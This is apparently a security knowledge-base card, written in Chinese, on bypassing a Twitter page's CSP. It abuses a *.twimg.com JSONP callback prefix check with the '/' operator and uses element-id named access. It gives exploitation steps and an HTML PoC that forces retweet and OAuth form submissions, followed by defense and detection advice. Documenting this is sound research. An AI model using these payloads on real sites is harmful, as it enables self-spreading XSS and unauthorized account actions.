---
id: web-generic-xss-csp-allowlist-twimg-jsonp-callback-slash-prefix-bypass
title: CSP 通配白名单 *.twimg.com JSONP callback 前缀校验绕过：callback=__twttr/fn 借 `/` 除法运算符求值右侧函数调用，window.__twttr 由元素 id 命名访问提供
type: scenario
domain: web
path: web/generic/xss
technique: csp-allowlist-jsonp-callback-prefix-slash-division-window-id
tags:
- xss
- csp
- csp-bypass
- allowlist
- jsonp
- callback
- named-access
- dom
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1325
  verified_at: '2026-12-16T16:04:27+08:00'
  notes: 已对照原文核对：CSP script-src 放行通配 https://*.twimg.com，syndication.twimg.com/timeline/profile?callback= 前缀须 __twttr 但允许 /，callback=__twttr/alert 返回 /**/__twttr/alert({...});，window.__twttr 由 id=__twttr 元素 named access 提供，callback=__twttr/frames[0].retweet_btn_form.submit 与 tweets.json?callback=__twttr/parent.frames[0].oauth_form.submit 同原文；无 CVE、无版本；dedup rec=new（google oauth revoke JSONP 无前缀校验机制不同）。
url: /docs/web/generic/xss/web-generic-xss-csp-allowlist-twimg-jsonp-callback-slash-prefix-bypass/
draft: false
kb_aliases:
- JSONP 回调前缀校验绕过
- callback=__twttr/alert
- 除法运算符绕过 callback 限制
- window id 命名访问全局变量
- '*.twimg.com CSP bypass'
- syndication.twimg.com JSONP
---

## 一句话结论

目标 CSP `script-src` 用通配放行了 `https://*.twimg.com`：白名单域 `syndication.twimg.com` 的 JSONP 接口 callback 参数有「必须以 `__twttr` 为前缀」的校验，但允许 `/`；把 callback 设为 `__twttr/alert`，响应变成 `/**/__twttr/alert({...});`——在 JS 里调用表达式优先级高于除号，被求值为 `window.__twttr / alert({...})`，右侧函数被调用（alert 弹窗）。`window.__twttr` 不必真实存在脚本定义：注入带 `id=__twttr` 的元素（如 `<iframe id=__twttr ...>`）即可凭 HTML 的 named access 在 window 上造出全局引用。把 `alert` 换成 `frames[0].retweet_btn_form.submit`、`parent.frames[0].oauth_form.submit` 等即可在同一源内调用任意方法，完成 CSP 绕过与后续动作。

## 原理

- **CSP 配置（原文 Twitter 卡页面）**：`script-src 'nonce-...' https://twitter.com https://*.twimg.com https://ton.twitter.com 'self'; object-src 'none'; default-src 'self'; frame-src ...`。通配 `https://*.twimg.com` 放行了 twimg 的所有子域；`object-src 'none'`、非白名单内联脚本被挡。
- **白名单上的 JSONP 端点**：`https://syndication.twimg.com/timeline/profile?callback=__twttr;user_id=12`（及 `syndication.twimg.com/tweets.json?...`）。回调值校验要求前缀必须是 `__twttr`（否则拒绝，例如 `__twttralert` 因未定义而报错）。
- **绕法的两半**：
  1. **`/` 运算符**：校验允许 `/`，于是 `callback=__twttr/alert` 生成响应 `/**/__twttr/alert({"headers":{...},"body":"[...]"});`。JS 中函数调用的优先级高于除法 → `__twttr / alert(JSON对象)`：先求值 `alert(...)`（弹窗），再把其返回值（undefined）参与除法。`/` 把必选前缀 `__twttr` 变成合法的被除数，而我们要的调用表达式落在右操作数位置被执行。
  2. **`window.__twttr` 的来源**：用 HTML 元素的 `id=__twttr`（如 `<iframe id=__twttr src=...>`，或 `<script id=__twttr ...>`）触发浏览器 named access on window——window 上自动出现同名全局属性 `__twttr`（指向该元素）；也可选在白名单脚本里找已定义 `__twttr` 的脚本。脚本执行时 `__twttr / alert(...)` 不因 `__twttr` 未定义而抛错。
- **可调用的方法**：callback 表达式右侧可写任意取属性/索引后跟调用的形式：
  - `callback=__twttr/alert` → `alert(JSON)`（`alert` 同步阻塞，可当等待 iframe 加载的延时）；
  - `callback=__twttr/frames[0].retweet_btn_form.submit` → `frames[0].retweet_btn_form.submit(JSON)`（提交同源 iframe 里的转发表单）；
  - `callback=__twttr/parent.frames[0].oauth_form.submit` → 提交父页面 frames[0] 的 OAuth 授权表单。
- **关于 `;user_id=12`**：`;` 在此是 URL 查询分隔符（类 `&`），不属于 callback 的值。
- **意义**：CSP 白名单域上的「callback 前缀/白名单校验」并不可靠——只要允许 `/`（或其它运算符字符），就能用运算符把合规前缀和任意调用表达式拼成合法 JS；同时全局变量的来源可以是任何带 id 的 HTML 元素，无需真实脚本。

## 触发条件

- CSP `script-src` 放行含 JSONP 端点的通配第三方域（原文 `https://*.twimg.com` → `syndication.twimg.com`）；
- 该 JSONP 的 callback 有前缀校验但允许 `/` 等运算符字符（或以其它方式能拼出表达式）；
- 页面存在 HTML 注入点，可插入 `<script src=...>` 与带 `id=__twttr` 的元素；
- 调用目标为同源可访问的方法（同一页面 window、同源 iframe 的 `frames[i]` 等）。

## 利用步骤

1. 读 CSP：找到被放行的第三方域（如 `*.twimg.com`），在其子域上找 JSONP 端点（`syndication.twimg.com/timeline/profile`）；
2. 试 callback 校验：`?callback=__twttr/alert` 看响应是否为 `/**/__twttr/alert({...});`；
3. 注入 `<iframe id=__twttr src=/intent/retweet?tweet_id=<目标推文>>` 得到 `window.__twttr` 并加载同源页面；
4. 注入 `<script src=//syndication.twimg.com/timeline/profile?callback=__twttr/alert;user_id=12>`（alert 阻塞争取 iframe 加载时间）；
5. 注入 `<script src=//syndication.twimg.com/timeline/profile?callback=__twttr/frames[0].retweet_btn_form.submit;user_id=12>` 调用 iframe 内转发表单的 submit → 完成转发（蠕虫传播）；
6. 同理用 `tweets.json?callback=__twttr/parent.frames[0].oauth_form.submit;ids=20` 提交 OAuth 授权表单（见关联卡）。

## PoC

```html
<!-- 获得 window.__twttr（named access）并加载同源表单页 -->
<iframe id=__twttr src=/intent/retweet?tweet_id=1114986988128624640></iframe>

<!-- 白名单 JSONP：callback=__twttr/alert → /**/__twttr/alert({...}); -->
<script src=//syndication.twimg.com/timeline/profile?callback=__twttr/alert;user_id=12></script>

<!-- 调用同源 iframe 表单 submit 触发转发 -->
<script src=//syndication.twimg.com/timeline/profile?callback=__twttr/frames[0].retweet_btn_form.submit;user_id=12></script>
```

```text
响应原文示例（callback=__twttr/alert）：
/**/__twttr/alert({"headers":{"status":200,"maxPosition":"1113300837160222720","minPosition":"1098761257606307840","xPolling":30,"time":1554668056},"body":"[...]"});
```

## 变体与关联

- 变体：callback 前缀校验换成允许 `,`、`[`、`=` 等其它字符时，也可用对应 JS 语法拼出调用表达式；`window.__twttr` 可来自任意 `id=__twttr` 元素或白名单脚本中已有的同名全局。
- 关联：[[web-generic-xss-csp-allowlist-google-oauth-revoke-jsonp-callback]]（白名单域 callback 反射 JSONP，本卡额外利用 callback 校验与 `/` 运算符拼表达式）、[[web-generic-xss-csp-self-jsonp-callback-bypass]]（同源 JSONP callback 绕过）、[[web-generic-xss-csp-allowlist-paypalobjects-jquery-youtube-gadget]]（白名单域旧库 gadget）；前置注入见 [[web-generic-xss-inline-json-script-close-nested-malformed-tag-strip-bypass]]，后续动作见 [[web-generic-xss-worm-same-origin-iframe-form-submit-retweet-oauth-csrf]]。
- 边界：CSP 精确到具体脚本路径/带 SRI 或使用 nonce + `strict-dynamic`；JSONP 端点在白名单域之外；callback 不允许任何运算符字符；无 HTML 注入点时不成立。

## 检测与防御

- 防御：CSP 不要用通配子域（`https://*.twimg.com` 过宽），只放行必需的具体脚本 URL 并配 SRI；优先 nonce/hash + `strict-dynamic`；审计白名单域上所有 callback/JSONP 端点，强制 callback 仅匹配严格标识符正则（`^[A-Za-z_$][\w$]*$`，且可用前缀白名单）；不要依赖 domain 通配。
- 检测：CSP 违规报告/代理日志中出现白名单域 `callback=` 值含 `/`、`[`、`(`、`.` 等非常规字符；页面出现 `id=__twttr` 与指向 syndication 域的 script；前端 DOM 审计对可疑命名访问元素告警。
